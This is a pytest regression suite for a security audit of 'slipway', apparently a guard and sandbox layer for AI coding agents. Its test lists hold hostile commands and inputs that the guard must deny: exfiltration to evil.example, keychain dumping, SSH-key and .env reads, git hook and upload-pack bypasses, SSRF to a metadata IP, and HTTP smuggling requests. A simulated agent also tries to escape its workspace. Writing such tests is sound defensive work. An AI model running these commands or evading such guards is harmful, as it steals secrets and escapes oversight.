"""Regression tests for every P0/P1/P2 security & correctness finding fixed in the full repo audit."""

from __future__ import annotations

import json
import os
import socket
import subprocess
import sys
from pathlib import Path
from typing import Any

import pytest
from helpers_app import authenticate_client, make_client, make_test_app, write_headers
from pydantic_ai.messages import ModelMessage, ModelResponse, TextPart, ToolCallPart
from pydantic_ai.models.function import AgentInfo, FunctionModel

from slipway import SlipwayError, config, docs, lock, readonly, state_atomic
from slipway.cli import cmd_core
from slipway.cli.install_cursor import merge_cursor_hooks
from slipway.config_sandbox import render_sandbox_settings, write_cursor_sandbox
from slipway.egress_policy import is_allowed_host, normalize_host, resolve_safe_ip
from slipway.egress_proxy import EgressAllowlistProxy
from slipway.git import merge as git_merge
from slipway.git import pr_threads
from slipway.providers_ollama import validate_ollama_base_url
from slipway.runners import codex as codex_runner
from slipway.runners import gemini as gemini_runner
from slipway.runners import headless_agent, headless_env, ollama_guard
from slipway.runners import ollama as ollama_runner

GUARD_SCRIPT = Path(__file__).resolve().parent.parent / "hooks" / "slipway-guard.py"


def _run_guard_raw(isolated_home: Path, raw_stdin: str) -> tuple[str, str]:
    env = {"PATH": os.environ.get("PATH", "/usr/bin:/bin"), "HOME": str(isolated_home), "LANG": "C.UTF-8"}
    proc = subprocess.run(
        ["/usr/bin/python3" if sys.platform == "darwin" else sys.executable, "-I", str(GUARD_SCRIPT)],
        input=raw_stdin,
        capture_output=True,
        text=True,
        env=env,
        timeout=10,
        check=False,
    )
    out = (proc.stdout or "").strip()
    if not out:
        return "allow", ""
    parsed = json.loads(out)
    hook_out = parsed.get("hookSpecificOutput")
    if isinstance(hook_out, dict):
        return str(hook_out.get("permissionDecision") or "allow"), str(hook_out.get("permissionDecisionReason") or "")
    if "permission" in parsed:
        return str(parsed["permission"]), str(parsed.get("agent_message") or "")
    return "allow", ""


def _run_guard(isolated_home: Path, payload: dict[str, Any]) -> tuple[str, str]:
    return _run_guard_raw(isolated_home, json.dumps(payload))


# ---------- 1. readonly.py bypasses (P0-1) ----------


@pytest.mark.parametrize(
    "cmd",
    [
        'echo "$(id)"',
        'echo "`id`"',
        'echo "`id`" >> ~/.slipway/PROJ-1/log.md',
        "sed -n 1p -i evil.txt",
        "sed -n 1p -e 'w /tmp/pwn' README.md",
        "rg --pre=sh foo .",
        "rg --pre-glob=*.txt foo .",
        "sort --compress-program=sh file.txt",
        'cat .e""nv',
        r"cat \.env",
        "cat .ENV.PRODUCTION",
        "cat ~/.SSH/id_ed25519",
    ],
)
def test_readonly_shell_blocks_command_substitution_exec_flags_and_quoted_secrets(cmd: str) -> None:
    assert readonly.read_only_shell(cmd, "PROJ-1") is False


# ---------- 2. gh api -f vs -F @file exfiltration (P0-2) ----------


def test_pr_threads_uses_raw_field_flag_for_strings_preventing_at_file_upload(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path
) -> None:
    calls: list[list[str]] = []

    def _fake_gh(cwd: Any, args: list[str], *, timeout: int = 30) -> str:
        calls.append(args)
        if args[:2] == ["repo", "view"]:
            return json.dumps({"owner": {"login": "org"}, "name": "repo"})
        return json.dumps({"data": {"addPullRequestReviewThreadReply": {"comment": {"url": "https://gh/1"}}}})

    monkeypatch.setattr(pr_threads, "_gh_call", _fake_gh)
    pr_threads.reply_review_thread(tmp_path, "PRRT_1", "@/etc/passwd")
    assert calls[-1][calls[-1].index("body=@/etc/passwd") - 1] == "-f"
    assert calls[-1][calls[-1].index("tid=PRRT_1") - 1] == "-f"

    pr_threads.list_review_threads(tmp_path, [42])
    assert calls[-1][calls[-1].index("owner=org") - 1] == "-f"
    assert calls[-1][calls[-1].index("name=repo") - 1] == "-f"
    assert calls[-1][calls[-1].index("pr=42") - 1] == "-F"


# ---------- 3. docs_comments path traversal & gate_check/CRLF/symlink (P1-1, P1-7, P2-2) ----------


def test_edit_comment_blocks_doc_path_traversal(isolated_home: Path) -> None:
    with pytest.raises(SlipwayError) as exc:
        docs.edit_comment("PROJ-10", "../../OTHER/review/spec", "c1", {"text": "x"}, "alice")
    assert exc.value.code == 400


def test_gate_check_marks_stale_on_newly_added_doc_and_handles_crlf(isolated_home: Path) -> None:
    tdir = isolated_home / ".slipway" / "PROJ-11"
    tdir.mkdir(parents=True)
    (tdir / "refined.md").write_bytes(b"# Intent\r\nLine 2\r\n")
    vers = docs.versions("PROJ-11", "refined")
    docs.decide("PROJ-11", "ticket", "approve", {"refined": vers[-1]["v"]}, by="alice")
    # CRLF file verifies cleanly without false-stale
    assert docs.gate_check("PROJ-11", "ticket")["status"] == "approved"
    # Adding a new unreviewed gate doc invalidates prior approval
    (tdir / "spec.md").write_text("# Unreviewed Spec\n", encoding="utf-8")
    assert docs.gate_check("PROJ-11", "ticket")["status"] == "stale"


def test_image_file_rejects_symlinks(isolated_home: Path) -> None:
    attach_dir = isolated_home / ".slipway" / "PROJ-12" / "review" / "attachments"
    attach_dir.mkdir(parents=True)
    secret = isolated_home / "secret.png"
    secret.write_bytes(b"\x89PNG\r\n\x1a\nSECRET")
    img_id = "a" * 24 + ".png"
    (attach_dir / img_id).symlink_to(secret)
    assert docs.image_file("PROJ-12", img_id) is None


# ---------- 4. jq flag allowlist in slipway state set (P1-2) ----------


@pytest.mark.parametrize(
    "bad_args",
    [
        ["--rawfile", "x", "/etc/passwd"],
        ["--slurpfile", "x", "/etc/passwd"],
        ["--argfile", "x", "/etc/passwd"],
        ["-f", "/tmp/script.jq"],
        ["-L", "/tmp"],
        ["--arg", "only_one"],
    ],
)
def test_validate_jq_extra_args_blocks_file_reading_flags(bad_args: list[str]) -> None:
    with pytest.raises(SlipwayError):
        cmd_core._validate_jq_extra_args(bad_args)


def test_validate_jq_extra_args_allows_arg_and_argjson() -> None:
    ok = ["--arg", "stage", "review", "--argjson", "n", "3"]
    assert cmd_core._validate_jq_extra_args(ok) == ok


# ---------- 5. ollamaBaseUrl SSRF & validation bypass (P1-3) ----------


@pytest.mark.parametrize(
    "bad_url",
    [
        "http://169.254.169.254",
        "http://evil.example:11434",
        "http://127.0.0.1:11434#fragment",
        "http://127.0.0.1:11434?query=1",
        "http://127.0.0.1:11434/arbitrary/path",
        "http://user:pass@127.0.0.1:11434",
        "ftp://127.0.0.1:11434",
    ],
)
def test_validate_ollama_base_url_blocks_ssrf_and_smuggling(bad_url: str) -> None:
    with pytest.raises(ValueError):
        validate_ollama_base_url(bad_url)


def test_api_runtime_rejects_bad_ollama_url_even_when_runtime_key_present(
    isolated_home: Path, write_config: Any
) -> None:
    write_config()
    app = make_test_app(isolated_home)
    with make_client(app) as client:
        authenticate_client(client, app.state.token)
        r = client.post(
            "/api/runtime",
            headers=write_headers("runtime"),
            json={"scope": "global", "runtime": "ollama", "ollamaBaseUrl": "http://169.254.169.254"},
        )
        assert r.status_code == 400


# ---------- 6. state_atomic fail-closed directory lock (P1-5) ----------


def test_acquire_dir_lock_fails_closed_when_lock_dir_non_empty(tmp_path: Path) -> None:
    lock_dir = tmp_path / "state.json.lock"
    lock_dir.mkdir()
    (lock_dir / "keep").write_text("x", encoding="utf-8")
    # Make lock dir appear stale so os.rmdir() raises OSError (Directory not empty)
    os.utime(lock_dir, (0, 0))
    with pytest.raises(SlipwayError, match="lock timeout"):
        state_atomic._acquire_dir_lock(lock_dir, retries=1)


# ---------- 7. headless role traversal & in-memory symlink-safe .env backup (P1-6, P0-1) ----------


def test_headless_agent_rejects_role_path_traversal(isolated_home: Path, write_config: Any) -> None:
    wt_root = isolated_home / "wt"
    wt = wt_root / "api" / "PROJ-20"
    wt.mkdir(parents=True)
    task = isolated_home / "task.md"
    task.write_text("mode: implement\n", encoding="utf-8")
    write_config(repos=[{"name": "api", "path": str(isolated_home / "repos" / "api")}], worktrees=str(wt_root))
    with pytest.raises(headless_env.HeadlessError, match="invalid role"):
        headless_agent.run_headless_agent(wt, "PROJ-20", "../../README", "code", task)


def test_backup_and_restore_env_in_memory_and_refuses_symlinks(tmp_path: Path) -> None:
    wt = tmp_path / "wt"
    outside = tmp_path / "outside"
    sub = wt / "apps" / "web"
    sub.mkdir(parents=True)
    outside.mkdir()
    (wt / ".ENV").write_text("SECRET=TOP\n", encoding="utf-8")
    (sub / ".env.production").write_text("NESTED=SECRET\n", encoding="utf-8")

    # Backup returns in-memory dict (no $TMPDIR plaintext files)
    snap = headless_env._backup_env_files(wt)
    assert isinstance(snap, dict)
    assert Path(".ENV") in snap and Path("apps/web/.env.production") in snap

    # Attack 1: replace .ENV with dangling symlink pointing outside worktree
    (wt / ".ENV").unlink()
    outside_target = outside / "leaked.txt"
    (wt / ".ENV").symlink_to(outside_target)
    # Attack 2: replace apps/web directory with symlink pointing outside worktree
    (sub / ".env.production").unlink()
    sub.rmdir()
    (wt / "apps" / "web").symlink_to(outside)

    headless_env._restore_env_files(wt, snap)
    # Neither symlink target outside the worktree may be written!
    assert not outside_target.exists()
    assert not (outside / ".env.production").exists()
    # Leaf symlink was unlinked and safely restored as a regular file inside wt
    assert not (wt / ".ENV").is_symlink()
    assert (wt / ".ENV").read_text(encoding="utf-8") == "SECRET=TOP\n"


# ---------- 8. git/merge fail-closed checks (P1-8) & lock ui: ownership (P2-1) ----------


def test_merge_pr_refuses_ticket_stop_and_null_check_conclusion(
    isolated_home: Path, write_config: Any, monkeypatch: pytest.MonkeyPatch
) -> None:
    repo = isolated_home / "repos" / "api"
    repo.mkdir(parents=True)
    write_config(repos=[{"name": "api", "path": str(repo)}])
    tdir = isolated_home / ".slipway" / "PROJ-30"
    tdir.mkdir(parents=True)
    (tdir / "STOP").write_text("halted\n", encoding="utf-8")

    with pytest.raises(SlipwayError, match="PROJ-30 is stopped"):
        git_merge.merge_pr("api", "PROJ-30", pr_number=1, dry_run=True)

    (tdir / "STOP").unlink()
    monkeypatch.setattr(
        git_merge.subprocess,
        "run",
        lambda *a, **kw: subprocess.CompletedProcess(a[0], 0, stdout="reviewer1\n", stderr=""),
    )
    pr_payload = {
        "number": 5,
        "state": "OPEN",
        "isDraft": False,
        "baseRefName": "main",
        "headRefName": "feat/PROJ-30",
        "headRefOid": "abc123",
        "reviewDecision": "APPROVED",
        "mergeable": "MERGEABLE",
        "latestReviews": [{"state": "APPROVED", "author": {"login": "teammate"}}],
        "statusCheckRollup": [{"name": "ci", "status": "COMPLETED", "conclusion": None}],
        "url": "https://github.com/org/api/pull/5",
    }
    monkeypatch.setattr(
        git_merge,
        "_run_gh",
        lambda cwd, args: subprocess.CompletedProcess(args, 0, stdout=json.dumps(pr_payload), stderr=""),
    )
    monkeypatch.setattr(git_merge, "list_review_threads", lambda cwd, prs: [])
    res = git_merge.merge_pr("api", "PROJ-30", pr_number=5, dry_run=True)
    assert res["ok"] is False
    assert any(not c["ok"] and "ci" in c["message"] for c in res["checks"])


def test_lock_ui_owner_requires_exact_match_not_pid_descendant() -> None:
    data = {"owner": "ui:run1", "pid": os.getpid()}
    assert lock.is_mine(data, "ui:run1") is True
    assert lock.is_mine(data, "ui:run2") is False
    assert lock.is_mine(data, "term:99999") is False


def test_config_filters_unsafe_branch_target_names(isolated_home: Path, write_config: Any) -> None:
    write_config(branches={"targets": ["--upload-pack=evil", "a..b", "release/v1", "main"]})
    assert config.get_config()["targets"] == ["release/v1", "main"]


# ---------- 9. Egress proxy IPv6 & HTTP smuggling hardening (P0-5) ----------


def test_egress_policy_preserves_unbracketed_ipv6() -> None:
    assert normalize_host("::1") == "::1"
    assert normalize_host("2606:4700::1") == "2606:4700::1"
    assert is_allowed_host("::1", ("::1",)) is True
    assert resolve_safe_ip("::1", 443, allow_loopback=True) == "::1"


@pytest.mark.parametrize(
    "raw_req",
    [
        # Bare LF injection smuggling Host header
        b"GET http://127.0.0.1:80/ HTTP/1.1\nHost: evil.test\r\n\r\n",
        # Duplicate Host headers
        b"GET http://127.0.0.1:80/ HTTP/1.1\r\nHost: 127.0.0.1:80\r\nHost: evil.test\r\n\r\n",
        # Empty Host header
        b"GET http://127.0.0.1:80/ HTTP/1.1\r\nHost:\r\n\r\n",
        # Non-CONNECT https:// URL
        b"GET https://127.0.0.1:443/ HTTP/1.1\r\nHost: 127.0.0.1:443\r\n\r\n",
        # Transfer-Encoding on plain HTTP
        b"POST http://127.0.0.1:80/ HTTP/1.1\r\nHost: 127.0.0.1:80\r\nTransfer-Encoding: chunked\r\n\r\n",
        # Invalid port number
        b"GET http://127.0.0.1:99999/ HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
    ],
)
def test_egress_proxy_rejects_http_smuggling_and_malformed_requests(raw_req: bytes) -> None:
    with EgressAllowlistProxy(("127.0.0.1",), allow_loopback_upstream=True, allowed_ports=(80, 443)) as proxy:
        with socket.create_connection(("127.0.0.1", proxy.port), timeout=5) as sock:
            sock.sendall(raw_req)
            resp = sock.recv(1024)
        assert b"400 Bad Request" in resp or b"403 Forbidden" in resp


# ---------- 10. Ollama workspace confinement, read-only review & fail-closed codex/gemini ----------


async def test_ollama_confines_file_tools_to_workspace_and_respects_read_only(
    isolated_home: Path, write_config: Any
) -> None:
    repo = isolated_home / "repos" / "api"
    outside = isolated_home / "outside.txt"
    repo.mkdir(parents=True)
    outside.write_text("OUTSIDE_DATA\n", encoding="utf-8")
    write_config(repos=[{"name": "api", "path": str(repo)}])

    returns: dict[str, str] = {}
    calls = [
        ("read_file", {"file_path": str(outside)}, "c1"),
        ("write_file", {"file_path": str(isolated_home / "pwn.txt"), "content": "x"}, "c2"),
        ("write_file", {"file_path": "ok.txt", "content": "x"}, "c3"),
        ("run_shell", {"command": "echo hi"}, "c4"),
    ]
    idx = {"i": 0}

    def _model(messages: list[ModelMessage], info: AgentInfo) -> ModelResponse:
        for m in messages:
            for p in getattr(m, "parts", []):
                if getattr(p, "part_kind", "") == "tool-return":
                    returns[str(p.tool_call_id)] = str(p.content)
        if idx["i"] < len(calls):
            name, args, cid = calls[idx["i"]]
            idx["i"] += 1
            return ModelResponse(parts=[ToolCallPart(tool_name=name, args=args, tool_call_id=cid)])
        return ModelResponse(parts=[TextPart(content="done")])

    async def _allow_all(t: str, inp: dict[str, Any], ctx: dict[str, Any]) -> dict[str, Any]:
        return {"behavior": "allow", "updatedInput": inp}

    events = [
        m
        async for m in ollama_runner.run_ollama(
            key="PROJ-40",
            prompt="test",
            model="qwen2.5-coder:14b",
            cwd=repo,
            can_use_tool=_allow_all,
            model_override=FunctionModel(_model),
            read_only=True,
        )
    ]
    assert events[-1]["subtype"] == "success"
    assert "denied" in returns["c1"].lower() and "OUTSIDE_DATA" not in returns["c1"]
    assert "read-only" in returns["c2"].lower()
    assert "read-only" in returns["c3"].lower()
    assert "read-only" in returns["c4"].lower()
    assert not (isolated_home / "pwn.txt").exists()


def test_ollama_guard_fails_closed_when_guard_script_missing(
    isolated_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(ollama_guard, "repo_root", lambda: isolated_home / "no-such-repo")
    deps = ollama_guard.OllamaDeps(
        key="PROJ-41", cwd=isolated_home, session_id="s1", transcript_path=isolated_home / "t.ndjson"
    )
    decision, reason = ollama_guard._check_guard("Read", {"file_path": "a.txt"}, deps)
    assert decision == "deny" and "fail-closed" in reason


async def test_codex_and_gemini_fail_closed_without_seatbelt_profile(tmp_path: Path) -> None:
    ev_c = [m async for m in codex_runner.run_codex(key="PROJ-42", prompt="hi", model="m", cwd=tmp_path)]
    ev_g = [m async for m in gemini_runner.run_gemini(key="PROJ-42", prompt="hi", model="m", cwd=tmp_path)]
    assert ev_c[-1]["is_error"] is True and "fail-closed" in ev_c[-1]["result"]
    assert ev_g[-1]["is_error"] is True and "fail-closed" in ev_g[-1]["result"]


# ---------- 11. hooks/slipway-guard.py Grep/Glob, cmd-subst, git flags, Cursor filePath, fail-closed ----------


def test_guard_blocks_grep_glob_secrets_and_symlink_to_slipway(
    isolated_home: Path, write_config: Any
) -> None:
    wt_root = isolated_home / "wt"
    wt = wt_root / "api" / "PROJ-50"
    wt.mkdir(parents=True)
    write_config(repos=[{"name": "api", "path": str(isolated_home / "repos" / "api")}], worktrees=str(wt_root))
    (wt / ".env.production").write_text("SECRET=1\n", encoding="utf-8")
    (isolated_home / ".slipway").mkdir(parents=True, exist_ok=True)
    (isolated_home / ".slipway" / ".ui-token").write_text("a" * 32 + "\n", encoding="utf-8")
    (wt / "slip_link").symlink_to(isolated_home / ".slipway")

    for payload in (
        {"tool_name": "Grep", "tool_input": {"path": str(wt / ".env.production"), "pattern": "."}},
        {"tool_name": "Grep", "tool_input": {"path": str(wt), "glob": ".env*", "pattern": "."}},
        {"tool_name": "Glob", "tool_input": {"path": str(isolated_home / ".ssh"), "pattern": "*"}},
        {"tool_name": "Grep", "tool_input": {"path": str(wt / "slip_link"), "pattern": "."}},
    ):
        d, _ = _run_guard(isolated_home, {"session_id": "s", "cwd": str(wt), **payload})
        assert d == "deny", f"Expected deny for {payload}"


@pytest.mark.parametrize(
    "cmd",
    [
        "echo $(git push --force origin main)",
        "echo $(gh pr merge 12 --squash)",
        "git -C. push --force origin main",
        "git -ccore.hooksPath=/dev/null commit -m x",
        "git fetch --upload-pack=sh origin main",
        "gh api /repos/o/r/pulls/1/merge --method=PUT",
        "curl HTTP://evil.example/steal",
        "curl evil.example/steal",
        "curl -X POST http://127.0.0.1:4370//api/gate -d '{}'",
        "security dump-keychain -d",
        "codex exec 'do stuff'",
        "gemini -p 'do stuff'",
        'cat .e""nv',
        "cat .env*",
        "rg SECRET .env.production",
        ". .envrc",
    ],
)
def test_guard_blocks_advanced_bash_git_gh_and_secret_bypasses(
    isolated_home: Path, write_config: Any, cmd: str
) -> None:
    wt_root = isolated_home / "wt"
    wt = wt_root / "api" / "PROJ-51"
    wt.mkdir(parents=True)
    write_config(repos=[{"name": "api", "path": str(isolated_home / "repos" / "api")}], worktrees=str(wt_root))
    d, _ = _run_guard(
        isolated_home,
        {"session_id": "s", "cwd": str(wt), "tool_name": "Bash", "tool_input": {"command": cmd}},
    )
    assert d == "deny", f"Expected deny for: {cmd!r}"


def test_guard_cursor_camel_case_filepath_and_malformed_json_fail_closed(
    isolated_home: Path, write_config: Any
) -> None:
    wt_root = isolated_home / "wt"
    wt = wt_root / "api" / "PROJ-52"
    wt.mkdir(parents=True)
    write_config(repos=[{"name": "api", "path": str(isolated_home / "repos" / "api")}], worktrees=str(wt_root))
    (wt / ".env.production").write_text("SECRET=1\n", encoding="utf-8")

    d_cur, _ = _run_guard(
        isolated_home,
        {
            "cursor_version": "1.0",
            "conversation_id": "c1",
            "workspace_roots": [str(wt)],
            "tool_name": "Read",
            "tool_input": {"filePath": str(wt / ".env.production")},
        },
    )
    assert d_cur == "deny"

    d_bad, _ = _run_guard_raw(isolated_home, "{not valid json")
    assert d_bad == "deny"


# ---------- 12. Sandbox configs & install_cursor tilde expansion (P1-1, P2-2) ----------


def test_sandbox_configs_include_secret_denies_and_cursor_tilde_expansion(
    isolated_home: Path, write_config: Any, tmp_path: Path
) -> None:
    wt_root = isolated_home / "wt"
    wt = wt_root / "api" / "PROJ-60"
    wt.mkdir(parents=True)
    subprocess.run(["git", "init", "-q", "-b", "main"], cwd=str(wt), check=True)
    write_config(repos=[{"name": "api", "path": str(isolated_home / "repos" / "api")}], worktrees=str(wt_root))

    rendered = render_sandbox_settings("PROJ-60")
    deny_read = rendered["sandbox"]["filesystem"]["denyRead"]
    assert "**/.env.*" in deny_read and "~/.ssh" in deny_read
    assert "Grep(**/.env.*)" in rendered["permissions"]["deny"]

    sb_file, cli_file = write_cursor_sandbox(wt)
    sb_doc = json.loads(sb_file.read_text(encoding="utf-8"))
    cli_doc = json.loads(cli_file.read_text(encoding="utf-8"))
    assert "**/.env.*" in sb_doc["denyRead"]
    assert any("approvals.json" in p for p in sb_doc["denyWrite"])
    assert "Read(**/.env.*)" in cli_doc["permissions"]["deny"]

    hooks_dst = tmp_path / "hooks.json"
    tpl = tmp_path / "tpl.json"
    tpl.write_text(
        json.dumps({"hooks": {"preToolUse": [{"command": "/usr/bin/python3 -I ~/.claude/hooks/slipway-guard.py"}]}}),
        encoding="utf-8",
    )
    added, changed = merge_cursor_hooks(hooks_dst, tpl, tmp_path / "bak", isolated_home)
    assert changed is True
    assert added == [f"/usr/bin/python3 -I {isolated_home}/.claude/hooks/slipway-guard.py"]
